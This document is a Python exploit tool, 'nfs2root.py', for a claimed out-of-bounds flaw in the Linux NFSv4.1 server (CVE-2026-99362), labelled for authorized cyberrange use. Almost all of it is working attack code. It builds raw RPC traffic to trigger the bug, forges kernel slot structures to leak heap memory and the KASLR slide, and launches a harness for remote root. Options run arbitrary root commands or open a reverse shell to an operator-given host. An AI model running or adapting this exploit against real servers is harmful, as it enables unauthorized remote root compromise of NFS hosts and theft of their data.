#!/usr/bin/env python3
"""NFS2ROOT -- CVE-2026-99362 (nfsd NFSv4.1 slot OOB), unified entrypoint.

Authorized cyberrange use only.  Everything happens over TCP/2049.

Modes
  exploit    (default) remote-only endgame: leak a page, vote the KASLR slide
             from the wire, gate, march, reclaim a kmalloc-64 nfsd4_conn,
             forge the usermode-helper request, close the socket, read the
             proof back over NFS.  No kcore/kallsyms in any decision.
             Delegates to experiments/tf2_endgame2.py (the measured 5/5 build).
  leak       stage 1 only: overflow a slot, replay its neighbours with a
             forged sl_datalen and dump the kernel heap read-back.
  trigger    stage 1 only: sweep cached/tag-length pairs and report which ones
             reach the zero-length cached reply (OOB write).
  slideonly  harness modes kept for debugging (delegated):
  march      run the slide vote / march / probe / bigwin paths directly.
  probe
  bigwin

Examples
  ./nfs2root.py 10.0.3.50                      # remote-only root, proof file
  ./nfs2root.py 10.0.3.50 --shell-host 198.51.100.7 --shell-port 4444
  ./nfs2root.py 10.0.3.50 leak --slide 0x3aa00000 --spray 8
  ./nfs2root.py 10.0.3.50 trigger --cached 80 --cached 100
  ./nfs2root.py 10.0.3.50 exploit --kc --slide-force truth   # INSTRUMENTED

The exploit mode inherits every knob of experiments/tf2_endgame2.py through
TF_* environment variables; the flags below are the stable subset.
"""
import argparse
import os
import random
import socket
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))


def _find_harness():
    """The canonical endgame, whether this script sits at the repo root or is
    shipped next to tf2_endgame2.py inside the lab guest."""
    for cand in (os.path.join(HERE, "experiments", "tf2_endgame2.py"),
                 os.path.join(HERE, "tf2_endgame2.py"),
                 os.path.join(os.path.dirname(HERE), "experiments",
                              "tf2_endgame2.py")):
        if os.path.isfile(cand):
            return cand
    return os.path.join(HERE, "experiments", "tf2_endgame2.py")


HARNESS = _find_harness()

VERSION = "2.0"
KTEXT = 0xFFFFFFFF81000000
# _text-relative offset of init_groups on 5.10.0-46-cloud-amd64 (also one of
# the anchors tf2_endgame2.py uses).  Used only by the stage-1 leak, which
# needs a real, non-NULL group_info in the forged slot credential.
INIT_GROUPS_OFF = 0x16526E8

HARNESS_MODES = ("exploit", "slideonly", "march", "probe", "bigwin")
LOCAL_MODES = ("leak", "trigger")
ALL_MODES = HARNESS_MODES + LOCAL_MODES
# tf2_endgame2.py calls its main mode `endgame`; keep that name working.
MODE_ALIASES = {"endgame": "exploit", "scan": "trigger"}

OP_EXCHANGE_ID, OP_CREATE_SESSION, OP_SEQUENCE = 42, 43, 53
AUTH_NULL, AUTH_UNIX = 0, 1


# --------------------------------------------------------------- wire helpers
def p32(x):
    return struct.pack(">I", x & 0xFFFFFFFF)


def p64(x):
    return struct.pack(">Q", x)


def opaque(b):
    return p32(len(b)) + b + b"\x00" * ((4 - len(b) % 4) % 4)


def rpc(xid, body, flavor=AUTH_UNIX):
    if flavor == AUTH_NULL:
        # AUTH_NULL also means rq_auth_slack == 0: the reply buffer can be
        # narrowed to exactly ca_maxresponsesize_cached, no 4-byte slack.
        cred = p32(AUTH_NULL) + p32(0)
    else:
        cred_body = p32(0) + opaque(b"poc") + p32(0) + p32(0) + p32(0)
        cred = p32(AUTH_UNIX) + p32(len(cred_body)) + cred_body
    return p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1) \
        + cred + p32(0) + p32(0) + body


def compound(tag, ops, minor=1):
    # COMPOUND4args is tag<>, minorversion, argarray<> (tag first).
    return opaque(tag) + p32(minor) + p32(len(ops)) + b"".join(ops)


def chan(cached, slots=1):
    return (p32(0) + p32(1048576) + p32(1048576) + p32(cached)
            + p32(16) + p32(slots) + p32(0))


def exchange_id(owner=None):
    if owner is None:
        owner = b"nfs2root-" + os.urandom(8).hex().encode()
    return p32(OP_EXCHANGE_ID) + p64(random.getrandbits(64)) \
        + opaque(owner) + p32(0) + p32(0) + p32(0)


def create_session(clientid, seq, cached, slots=1):
    # csa_cb_program and csa_sec_parms are required.  The cached limit that
    # reaches the vulnerable path is the FORWARD channel's.
    return p32(OP_CREATE_SESSION) + p64(clientid) + p32(seq) + p32(0) \
        + chan(cached, slots) + chan(0, 1) + p32(0) + p32(1) + p32(0)


def sequence(sid, seqid, cachethis=1, slotid=0):
    return (p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slotid)
            + p32(0) + p32(cachethis))


def frag(x):
    return p32(0x80000000 | len(x)) + x


def recv_reply(s, xid):
    """Read one RPC reply; return the NFS body or None."""
    data = b""
    while True:
        hdr = s.recv(4)
        if len(hdr) < 4:
            return None
        n = struct.unpack(">I", hdr)[0]
        last, n = bool(n & 0x80000000), n & 0x7FFFFFFF
        chunk = b""
        while len(chunk) < n:
            part = s.recv(n - len(chunk))
            if not part:
                return None
            chunk += part
        data += chunk
        if last:
            break
    if len(data) < 24 or data[:4] != p32(xid) or data[4:8] != p32(1):
        return None
    if data[8:12] != p32(0):          # reply_stat != MSG_ACCEPTED
        return None
    vlen = struct.unpack(">I", data[16:20])[0]
    off = 20 + ((vlen + 3) // 4) * 4
    if off + 4 > len(data):
        return None
    accept_stat = struct.unpack(">I", data[off:off + 4])[0]
    if accept_stat != 0:              # not RPC_SUCCESS
        return None
    body = data[off + 4:]
    return body if len(body) >= 4 else None


def parse_ops(res):
    """Parse COMPOUND4res into (nfs_status, [(opnum, status, extra), ...])."""
    if res is None or len(res) < 4:
        return None, []
    status = struct.unpack(">I", res[0:4])[0]
    if status != 0:
        return status, []
    off = 4
    if off + 4 > len(res):
        return status, []
    taglen = struct.unpack(">I", res[off:off + 4])[0]
    off += 4
    off += taglen + ((4 - taglen % 4) % 4)
    if off + 4 > len(res):
        return status, []
    nres = struct.unpack(">I", res[off:off + 4])[0]
    off += 4
    out = []
    for _ in range(nres):
        # A truncated reply is the expected trigger signature: the encoder
        # stopped after the opcode, before the status word.
        if off + 8 > len(res):
            break
        opnum, op_status = struct.unpack(">II", res[off:off + 8])
        off += 8
        extra = None
        if opnum == OP_EXCHANGE_ID and off + 8 <= len(res):
            extra = struct.unpack(">Q", res[off:off + 8])[0]
            off += 8
        elif opnum == OP_CREATE_SESSION:
            extra = res[off:off + 16]
            off += 16
        elif opnum == OP_SEQUENCE:
            off += 24
        out.append((opnum, op_status, extra))
    return status, out


def _u32(buf, off):
    if off + 4 > len(buf):
        raise struct.error("truncated reply")
    return struct.unpack(">I", buf[off:off + 4])[0]


def parse_create_session(res):
    """Pull the sessionid and granted forward-channel attrs from a reply."""
    if res is None or len(res) < 8:
        return None
    try:
        if _u32(res, 0) != 0:
            return None
        off = 4
        taglen = _u32(res, off)
        off += 4
        off += taglen + ((4 - taglen % 4) % 4)
        nres = _u32(res, off)
        off += 4
        if nres < 1 or off + 8 > len(res):
            return None
        opnum, opst = _u32(res, off), _u32(res, off + 4)
        off += 8
        if opnum != OP_CREATE_SESSION or opst != 0 or off + 16 + 8 + 28 > len(res):
            return None
        sid = res[off:off + 16]
        off += 16
        seq, flags = _u32(res, off), _u32(res, off + 4)
        off += 8
        fore = [_u32(res, off + 4 * i) for i in range(6)]
    except struct.error:
        return None
    return {
        "sid": sid, "seq": seq, "flags": flags,
        "maxreq": fore[1], "maxresp": fore[2], "cached": fore[3],
        "maxops": fore[4], "maxreqs": fore[5],
    }


def build_corrupt_tag(datalen, tag_len=64, group_info=None):
    """Tag bytes that turn the neighbouring slot into a cached reply with an
    attacker-chosen sl_datalen (sizeof(nfsd4_slot) == 72, sl_data at 71)."""
    if tag_len < 64:
        raise ValueError("tag must be at least 64 bytes")
    if group_info is None:
        raise ValueError("need --slide or --init-groups")
    tag = bytearray(tag_len)
    # AUTH_NULL credentials as svcauth_null_accept() builds them: uid/gid -1,
    # cr_group_info -> a real group_info with ngroups == 0 (init_groups).
    struct.pack_into("<I", tag, 1, 0xFFFFFFFF)   # cr_uid
    struct.pack_into("<I", tag, 5, 0xFFFFFFFF)   # cr_gid
    struct.pack_into("<Q", tag, 9, group_info)   # cr_group_info
    struct.pack_into("<I", tag, 57, datalen)     # sl_datalen
    struct.pack_into("<H", tag, 61, 1)           # sl_opcnt
    tag[63] = 0x02 | 0x04 | 0x08                 # CACHETHIS|INITIALIZED|CACHED
    return bytes(tag)


def dump_leak(blob, out_path=None):
    ptrs = []
    for i in range(0, len(blob) - 7, 8):
        v = int.from_bytes(blob[i:i + 8], "little")
        if 0xFFFF800000000000 <= v <= 0xFFFFFFFFFFFFFFFF:
            ptrs.append((i, v))
    for i in range(len(blob) - 7):
        if i % 8:
            v = int.from_bytes(blob[i:i + 8], "little")
            if 0xFFFF800000000000 <= v <= 0xFFFFFFFFFFFFFFFF:
                ptrs.append((i, v))
    nz = [i for i, b in enumerate(blob) if b][:16]
    print(f"[*] leak: {len(blob)} bytes, {len(ptrs)} kernel-looking pointers, "
          f"first non-zero offsets {nz}")
    for i, v in ptrs[:20]:
        print(f"    +0x{i:04x}  {v:#018x}")
    if out_path:
        with open(out_path, "wb") as fh:
            fh.write(blob)
        print(f"[*] raw leak written to {out_path}")
    return ptrs


# ------------------------------------------------------------------ stage one
def attempt(host, port, cached, tag_len, slots=1, timeout=5.0):
    """One EXCHANGE_ID -> CREATE_SESSION -> SEQUENCE probe.

    verdict: None (nothing seen) | "hit" | "suspect" (connection died).
    """
    xid = random.getrandbits(32) & 0xFFFF0000
    s = socket.create_connection((host, port), timeout=timeout)
    s.settimeout(timeout)
    try:
        s.sendall(frag(rpc(xid + 1, compound(b"eid", [exchange_id()]))))
        res = recv_reply(s, xid + 1)
        if res is None:
            return None, "EXCHANGE_ID: no reply"
        status, ops = parse_ops(res)
        clientid = ops[0][2] if len(ops) == 1 and ops[0][1] == 0 else None
        if clientid is None:
            return None, f"EXCHANGE_ID rejected: nfs_status={status} ops={ops}"

        s.sendall(frag(rpc(xid + 2, compound(
            b"cs", [create_session(clientid, 1, cached, slots)]))))
        res = recv_reply(s, xid + 2)
        if res is None:
            return None, "CREATE_SESSION: no reply"
        status, ops = parse_ops(res)
        sid = ops[0][2] if len(ops) == 1 and ops[0][1] == 0 else None
        if sid is None:
            return None, f"CREATE_SESSION rejected: nfs_status={status} ops={ops}"

        tag = b"A" * tag_len
        # CREATE_SESSION's csa_sequence is 1; the first SEQUENCE reuses it.
        s.sendall(frag(rpc(xid + 3, compound(tag, [sequence(sid, 1, 1)]))))
        try:
            res = recv_reply(s, xid + 3)
        except (socket.timeout, ConnectionError, OSError) as exc:
            return "suspect", (f"connection died on trigger ({exc!r}) -- "
                               f"check dmesg on {host} for nfsd oops/KASAN")
        if res is None:
            return "suspect", (f"malformed/absent SEQUENCE reply (tag_len={tag_len}, "
                               f"cached={cached}) -- check dmesg for OOB write")
        status, ops = parse_ops(res)
        expected = 4 + 4 + ((tag_len + 3) // 4) * 4 + 4 + 8
        if status == 0 and len(res) >= expected and ops and ops[-1][1] == 0:
            return None, f"no trigger: SEQUENCE answered normally (reply_len={len(res)})"
        return "hit", (f"ops={ops} nfs_status={status} reply_len={len(res)} "
                       f"(tag_len={tag_len}, cached={cached}) -- check dmesg")
    finally:
        s.close()


def trigger_sweep(host, port, cached_opts, slots, timeout):
    hits = []
    for cached in cached_opts:
        print(f"[*] target {host}:{port} (fore maxresp_cached={cached}, "
              f"slots={slots})")
        for tag_len in range(0, max(0, cached) + 1, 4):
            try:
                verdict, msg = attempt(host, port, cached, tag_len, slots,
                                       timeout=timeout)
            except (socket.timeout, ConnectionResetError, BrokenPipeError,
                    OSError) as exc:
                print(f"[cached={cached:>4} tag={tag_len:>4}] socket error: "
                      f"{exc!r} -- if dmesg shows an nfsd oops here, the trigger landed")
                continue
            print(f"[cached={cached:>4} tag={tag_len:>4}] {msg}")
            if verdict:
                hits.append({"verdict": verdict, "cached": cached,
                             "tag_len": tag_len})
    print("[*] candidate hits (cached, tag_len, verdict): "
          f"{[(h['cached'], h['tag_len'], h['verdict']) for h in hits]}")
    print("[*] check dmesg on the target for slab-out-of-bounds / "
          "nfsd4_sequence_done")
    return hits


def leak_stage(host, port, cached=100, slots=32, nsessions=1, datalen=3840,
               tag_len=64, timeout=10.0, spray=0, triggers=8, scan_all=False,
               group_info=None, out_dir="temp"):
    """Overflow slots, replay their neighbours with a forged sl_datalen and
    dump the kernel heap read back over TCP/2049."""
    os.makedirs(out_dir, exist_ok=True)
    sock = socket.create_connection((host, port), timeout=timeout)
    sock.settimeout(timeout)
    flavor = AUTH_NULL
    counter = [random.getrandbits(31) & 0x7FF00000]

    def call(body):
        counter[0] += 1
        xid = counter[0]
        sock.sendall(frag(rpc(xid, body, flavor)))
        return xid, recv_reply(sock, xid)

    try:
        sessions = []
        nonce = os.urandom(3).hex()
        if spray:
            for k in range(spray):
                owner = f"nfs2root-{nonce}-{k:06d}-".encode().ljust(80, b"x")
                _x, res = call(compound(b"eid", [exchange_id(owner)]))
                status, ops = parse_ops(res)
                if not ops or ops[0][1] != 0:
                    print(f"[!] EXCHANGE_ID spray {k} failed: nfs_status={status}")
                    return None
                clientid = ops[0][2]
                _x, res = call(compound(b"cs", [create_session(
                    clientid, 1, cached, slots)]))
                info = parse_create_session(res)
                if not info:
                    print(f"[!] CREATE_SESSION spray {k} rejected")
                    return None
                sessions.append(info)
                if (k + 1) % 8 == 0:
                    print(f"[*] sprayed {k + 1}/{spray} clients "
                          f"({(k + 1) * info['maxreqs']} slots)")
        else:
            _x, res = call(compound(b"eid", [exchange_id()]))
            status, ops = parse_ops(res)
            if not ops or ops[0][1] != 0:
                print(f"[!] EXCHANGE_ID failed: nfs_status={status} ops={ops}")
                return None
            clientid = ops[0][2]
            for k in range(nsessions):
                _x, res = call(compound(b"cs", [create_session(
                    clientid, k + 1, cached, slots)]))
                info = parse_create_session(res)
                if not info:
                    print(f"[!] CREATE_SESSION #{k} rejected")
                    return None
                sessions.append(info)

        total = sum(min(s["maxreqs"], slots) for s in sessions)
        print(f"[*] {len(sessions)} session(s), {total} slots, cached={cached}")

        tag = build_corrupt_tag(datalen, tag_len, group_info)
        trig = {}
        for si in range(min(triggers, len(sessions))):
            txid, tr = call(compound(tag, [sequence(sessions[si]["sid"], 1, 1, 0)]))
            if tr is None:
                print(f"[!] trigger session {si} got no reply")
                return None
            trig[txid] = tr
            print(f"[*] trigger session {si}: reply {len(tr)} bytes, "
                  f"status/ops {parse_ops(tr)}")
        scan_idx = (range(len(sessions)) if scan_all
                    else range(min(triggers, len(sessions))))
        print(f"[*] {len(trig)} trigger(s) sent, scanning "
              f"{sum(min(sessions[i]['maxreqs'], slots) for i in scan_idx)} slots")

        statuses = {}
        for si in scan_idx:
            sess = sessions[si]
            n = min(sess["maxreqs"], slots)
            print(f"[*] scan session {si}", flush=True)
            for j in range(n):
                _x, rr = call(compound(b"", [sequence(sess["sid"], 0, 1, j)]))
                if rr is None:
                    print(f"[!] replay session {si} slot {j} got no reply")
                    return None
                st, _ops = parse_ops(rr)
                statuses[st] = statuses.get(st, 0) + 1
                if len(rr) <= 512:
                    continue
                leaked = rr[-datalen:] if len(rr) >= datalen else rr[56:]
                print(f"[+] session {si} slot {j}: replay {len(rr)} bytes, "
                      f"cached blob {len(leaked)} bytes, head={leaked[:8].hex()}")
                with open(os.path.join(out_dir, "nfs2root-replay.bin"), "wb") as fh:
                    fh.write(rr)
                return dump_leak(leaked, os.path.join(out_dir, "nfs2root-leak.bin"))
        print(f"[*] no corrupted neighbouring slot found this run "
              f"(replay statuses: {statuses})")
        return None
    finally:
        sock.close()


# ----------------------------------------------------------------------- CLI
def _port(value):
    n = int(value, 0)
    if not 0 < n < 65536:
        raise argparse.ArgumentTypeError(f"invalid port {value!r}")
    return n


def _port0(value):
    n = int(value, 0)
    if not 0 <= n < 65536:
        raise argparse.ArgumentTypeError(f"invalid port {value!r}")
    return n


def _int0(value):
    try:
        return int(value, 0)
    except ValueError:
        raise argparse.ArgumentTypeError(f"invalid integer {value!r}")


def build_parser():
    p = argparse.ArgumentParser(
        prog="nfs2root.py",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=("CVE-2026-99362 (nfsd NFSv4.1 slot OOB) unified entrypoint. "
                     "Remote-only by default; authorized cyberrange use only."),
        epilog="""examples:
  nfs2root.py 10.0.3.50
  nfs2root.py 127.0.0.1 12049 exploit
  nfs2root.py 10.0.3.50 --export /export/nfs
  nfs2root.py 127.0.0.1 12049 exploit --shell-host 10.0.2.2 --shell-port 4444
  nfs2root.py 10.0.3.50 leak --slide 0x3aa00000

The callback address is handed to the helper through the NFS export: the
attacker needs no local file on the server.
""")
    p.add_argument("host", help="target NFS server")
    p.add_argument("port", nargs="?", default=None,
                   help="nfsd port (default 2049)")
    p.add_argument("mode", nargs="?", default=None, metavar="MODE",
                   help="one of: " + ", ".join(ALL_MODES) +
                        " (default: exploit)")

    g = p.add_argument_group("stage-1 (leak / trigger)")
    g.add_argument("--cached", type=_int0, action="append",
                   help="forward ca_maxresponsesize_cached to try (repeatable; "
                        "default 80 for trigger, 100 for leak)")
    g.add_argument("--slots", type=int, default=1,
                   help="forward ca_maxrequests, i.e. slots per session (default 1)")
    g.add_argument("--nsessions", type=int, default=1,
                   help="sessions to spray before leaking (default 1)")
    g.add_argument("--datalen", type=int, default=3840,
                   help="forged sl_datalen for the leak read (default 3840)")
    g.add_argument("--tag-len", type=int, default=64,
                   help="crafted trigger tag length (default 64)")
    g.add_argument("--spray", type=int, default=0,
                   help="clients to spray with an 80-byte name (kmalloc-96) "
                        "before triggering")
    g.add_argument("--triggers", type=int, default=8,
                   help="how many early sessions get a trigger (default 8)")
    g.add_argument("--scan-all", action="store_true",
                   help="scan every sprayed session, not only the triggered ones")
    g.add_argument("--slide", type=_int0, default=None,
                   help="target KASLR slide, e.g. 0x3aa00000 (leak needs it)")
    g.add_argument("--init-groups", type=_int0, default=None,
                   help="absolute address of init_groups (overrides --slide)")
    g.add_argument("--out-dir", default="temp",
                   help="where leak artifacts are written (default: temp)")

    g = p.add_argument_group("exploit")
    g.add_argument("--export", default=None, metavar="DIR",
                   help="server-side export directory (default /srv/nfs/shared); "
                        "the helper and the proof/config files live there")
    g.add_argument("--cmd", default=None, metavar="SH_CMD",
                   help="shell command run as root by the forged /bin/sh -c "
                        "(max 27 bytes; default <export>/x, i.e. the uploaded "
                        "helper). No upload needed: run a server one-liner or "
                        "fetch a script")
    g.add_argument("--proof", default=None,
                   help="proof file path (default /srv/nfs/shared/p)")
    g.add_argument("--retries", type=int, default=None,
                   help="pre-trigger attempts with a fresh chain (default 1)")
    g.add_argument("--retry-trigger", action="store_true",
                   help="retry even after a trigger produced no proof")
    g.add_argument("--no-trigger", action="store_true",
                   help="stop before the trigger (dry chain)")
    g.add_argument("--pre", type=int, default=None,
                   help="transports connected before CREATE_SESSION (default 48)")
    g.add_argument("--filler", type=int, default=None,
                   help="unbound transports kept open (default 96)")
    g.add_argument("--warmup", type=int, default=None,
                   help="throwaway warmup cycles (default 1)")
    g.add_argument("--no-impl-names", action="store_true",
                   help="disable implementer-domain placement of A/S")
    g.add_argument("--shell-host", default=None,
                   help="host the reverse shell connects back to")
    g.add_argument("--shell-port", type=_port0, default=None,
                   help="reverse-shell listener port; with --shell-host, the "
                        "run hands over an interactive root shell instead of "
                        "only writing the proof file")
    g.add_argument("--shell-bind", default=None,
                   help="listener bind address (default 0.0.0.0)")
    g.add_argument("--shell-timeout", type=float, default=None,
                   help="seconds to accept/probe the shell (default 20)")
    g.add_argument("--shell-cfg", default=None,
                   help="file read by the helper for shell host/port "
                        "(default /tmp/tf_shell)")
    g.add_argument("--boot-id", default=None,
                   help="BOOT_ID label (default t<epoch>)")
    g.add_argument("--jsonl", default=None,
                   help="ledger path (default experiments/tf2_<BOOT_ID>.jsonl)")
    g.add_argument("--rpc-timeout", type=float, default=None,
                   help="per-RPC timeout in seconds (default 120)")
    g.add_argument("--verbose", action="store_true",
                   help="keep the per-mark debug flood (default: compact "
                        "progress lines + final id)")
    g.add_argument("--quiet", action="store_true", help=argparse.SUPPRESS)

    g = p.add_argument_group("instrumentation (NOT remote-only)")
    g.add_argument("--kc", action="store_true",
                   help="read /proc/kcore + /proc/kallsyms to score the run "
                        "(requires root; never feeds a decision)")
    g.add_argument("--slide-force", default=None,
                   help="force the slide (hex) or 'truth' -- instrumented only")
    g.add_argument("--kc-sess", dest="kc_sess", action="store_true", default=None,
                   help="instrument the session scan too")
    g.add_argument("--no-kc-sess", dest="kc_sess", action="store_false",
                   help="skip the expensive session scan")

    g = p.add_argument_group("compatibility")
    g.add_argument("--leak", action="store_true",
                   help="alias for MODE=leak (old nfs2root_poc.py flag)")
    g.add_argument("--ssh-user", help=argparse.SUPPRESS)
    g.add_argument("--ssh-pass", help=argparse.SUPPRESS)
    g.add_argument("--cleanup", action="store_true", help=argparse.SUPPRESS)
    g.add_argument("--no-oracle", action="store_true", help=argparse.SUPPRESS)
    p.add_argument("--dry-run", action="store_true",
                   help="print the resolved harness command/env, do not run")
    p.add_argument("--version", action="version", version=f"nfs2root {VERSION}")

    # Keep the help readable: the research/debug knobs stay accepted but are
    # hidden (they are documented in README/experiments, not in --help).
    hidden = {
        "cached", "slots", "nsessions", "datalen", "tag_len", "spray",
        "triggers", "scan_all", "slide", "init_groups", "out_dir",
        "proof", "retries", "retry_trigger", "no_trigger", "pre", "filler",
        "warmup", "no_impl_names", "shell_bind", "shell_timeout",
        "shell_cfg", "boot_id", "jsonl", "rpc_timeout", "kc", "slide_force",
        "kc_sess", "leak", "quiet", "ssh_user", "ssh_pass", "cleanup",
        "no_oracle", "dry_run",
    }
    for action in p._actions:
        if action.dest in hidden:
            action.help = argparse.SUPPRESS
    return p


def warn(msg):
    print(f"[!] {msg}", file=sys.stderr)


def _resolve_target(parser, args):
    """Allow the legacy `host [port]` and `host [port] MODE` orders."""
    port, mode = 2049, "exploit"
    first, second = args.port, args.mode
    if first is not None and (first in ALL_MODES or first in MODE_ALIASES):
        mode, first = first, None
    if first is not None:
        try:
            port = _port(first)
        except (ValueError, argparse.ArgumentTypeError) as exc:
            parser.error(str(exc))
    if second is not None:
        if second not in ALL_MODES and second not in MODE_ALIASES:
            parser.error("invalid MODE %r (choose from %s)"
                         % (second, ", ".join(ALL_MODES + tuple(MODE_ALIASES))))
        mode = second
    return port, MODE_ALIASES.get(mode, mode)


def main(argv=None):
    parser = build_parser()
    args = parser.parse_args(argv)
    args.port, args.mode = _resolve_target(parser, args)
    mode = "leak" if args.leak else args.mode
    if args.leak and args.mode not in ("exploit", "leak"):
        warn("--leak overrides MODE=%s" % args.mode)

    # Removed oracle-era flags: keep old command lines working, honestly.
    dropped = [f for f in ("ssh_user", "ssh_pass", "cleanup", "no_oracle")
               if getattr(args, f) not in (None, False)]
    if dropped:
        warn("ignoring removed flag(s) --%s: the chain is remote-only and needs "
             "no SSH/kcore oracle" % ", --".join(f.replace("_", "-") for f in dropped))

    if args.slide_force is not None and not args.kc:
        warn("--slide-force without --kc is still instrumented (forced slide)")

    if bool(args.shell_host) != bool(args.shell_port):
        parser.error("--shell-host and --shell-port must be given together")
    shell_mode = args.shell_port is not None

    if mode in LOCAL_MODES:
        if args.cmd or args.proof or shell_mode:
            warn("endgame flags ignored in %s mode" % mode)
        cached = args.cached or ([100] if mode == "leak" else [80])
        if mode == "leak":
            group_info = args.init_groups
            if group_info is None and args.slide is not None:
                group_info = KTEXT + INIT_GROUPS_OFF + args.slide
            if group_info is None:
                warn("the leak stage needs the target's KASLR slide: pass "
                     "--slide (e.g. 0x3aa00000) or --init-groups")
                return 2
            if args.dry_run:
                print(f"[dry-run] leak {args.host}:{args.port} cached={cached[0]} "
                      f"slots={args.slots} datalen={args.datalen} "
                      f"group_info={group_info:#x} out={args.out_dir}")
                return 0
            try:
                blob = leak_stage(
                    args.host, args.port, cached=cached[0], slots=args.slots,
                    nsessions=args.nsessions, datalen=args.datalen,
                    tag_len=args.tag_len, spray=args.spray,
                    triggers=args.triggers, scan_all=args.scan_all,
                    group_info=group_info, out_dir=args.out_dir)
            except OSError as exc:
                warn(f"cannot reach {args.host}:{args.port}: {exc!r}")
                return 1
            return 0 if blob else 1

        if args.dry_run:
            print(f"[dry-run] trigger {args.host}:{args.port} cached={cached} "
                  f"slots={args.slots}")
            return 0
        try:
            trigger_sweep(args.host, args.port, cached, args.slots, 5.0)
        except OSError as exc:
            warn(f"cannot reach {args.host}:{args.port}: {exc!r}")
            return 1
        return 0

    # ---------------------------------------------------------- endgame modes
    raw_argv = list(argv) if argv is not None else sys.argv[1:]

    def _given(flag):
        return any(a == flag or a.startswith(flag + "=") for a in raw_argv)

    given = [f for f in ("--cached", "--slots", "--slide", "--init-groups",
                         "--spray", "--nsessions", "--datalen", "--tag-len",
                         "--triggers", "--scan-all", "--out-dir") if _given(f)]
    if given:
        warn("stage-1 flag(s) %s ignored by MODE=%s (they apply to leak/trigger)"
             % (", ".join(given), mode))
    if args.kc and os.geteuid() != 0:
        warn("--kc needs root (reads /proc/kcore); run with sudo -n, or drop --kc")
        return 2
    if args.kc and not args.dry_run:
        warn("INSTRUMENTED run (--kc): the kcore/kallsyms reads are scoring "
             "only, never decisions -- but this is not a remote-only run")
    if args.slide_force is not None and not args.dry_run:
        warn("INSTRUMENTED run (--slide-force): the slide is forced; this is "
             "not a remote-only run")
    if not os.path.isfile(HARNESS):
        warn(f"endgame implementation missing: {HARNESS}")
        return 1

    env = dict(os.environ)
    applied = {}
    export_dir = None
    if args.export:
        export_dir = args.export.rstrip("/") or "/"
        if args.cmd is None:
            args.cmd = export_dir + "/x"
        if args.proof is None:
            args.proof = export_dir + "/p"
        env["TF_EXPORT_DIR"] = applied["TF_EXPORT_DIR"] = export_dir
    if args.cmd is not None and len(args.cmd.encode()) > 27:
        parser.error("--cmd is limited to 27 bytes (the /bin/sh -c argument "
                     "lives in one 64-byte forged slot); use a short "
                     "one-liner or fetch a script")
    mapping = {
        "TF_PAYLOAD": "shell" if shell_mode else None,
        "TF_CMD": args.cmd,
        "TF_PROOF": args.proof,
        "TF_RETRIES": None if args.retries is None else str(args.retries),
        "TF_PRE": None if args.pre is None else str(args.pre),
        "TF_FILLER": None if args.filler is None else str(args.filler),
        "TF_WARMUP": None if args.warmup is None else str(args.warmup),
        "TF_SHELL_HOST": args.shell_host,
        "TF_SHELL_PORT": None if args.shell_port is None else str(args.shell_port),
        "TF_SHELL_BIND": args.shell_bind,
        "TF_SHELL_CFG": args.shell_cfg,
        "TF_SHELL_TIMEOUT": (None if args.shell_timeout is None
                             else str(args.shell_timeout)),
        "BOOT_ID": args.boot_id,
        "TF_LIVE_JSONL": args.jsonl,
        "TF_RPC_TIMEOUT": (None if args.rpc_timeout is None
                           else str(args.rpc_timeout)),
    }
    for key, value in mapping.items():
        if value is not None:
            env[key] = value
            applied[key] = value
    if args.retry_trigger:
        env["TF_RETRY_TRIGGER"] = applied["TF_RETRY_TRIGGER"] = "1"
    if args.no_trigger:
        env["TF_NO_TRIGGER"] = applied["TF_NO_TRIGGER"] = "1"
    if args.no_impl_names:
        env["TF_IMPL_NAMES"] = applied["TF_IMPL_NAMES"] = "0"
    if shell_mode:
        # Giving a callback address means the operator wants the shell itself:
        # the harness listens on --shell-port and relays its stdio here.
        env["TF_SHELL_INTERACTIVE"] = applied["TF_SHELL_INTERACTIVE"] = "1"
    env["TF_QUIET"] = applied["TF_QUIET"] = "0" if args.verbose else "1"
    if args.kc:
        env["TF_KC"] = applied["TF_KC"] = "1"
    if args.kc_sess is not None:
        v = "1" if args.kc_sess else "0"
        env["TF_KC_SESS"] = applied["TF_KC_SESS"] = v
    if args.slide_force is not None:
        force = args.slide_force
        if force != "truth":
            force = hex(int(force, 0))
        env["TF_SLIDE_FORCE"] = applied["TF_SLIDE_FORCE"] = force

    cmd = [sys.executable, HARNESS, args.host, str(args.port), mode]
    if args.dry_run:
        print("[dry-run] exec:", " ".join(cmd))
        for k in sorted(applied):
            print(f"[dry-run]   {k}={applied[k]}")
        return 0

    # Replace this process: the harness owns the terminal, signals and exit code.
    try:
        os.execvpe(sys.executable, cmd, env)
    except OSError as exc:
        warn(f"cannot exec the harness: {exc!r}")
        return 1


if __name__ == "__main__":
    sys.exit(main())
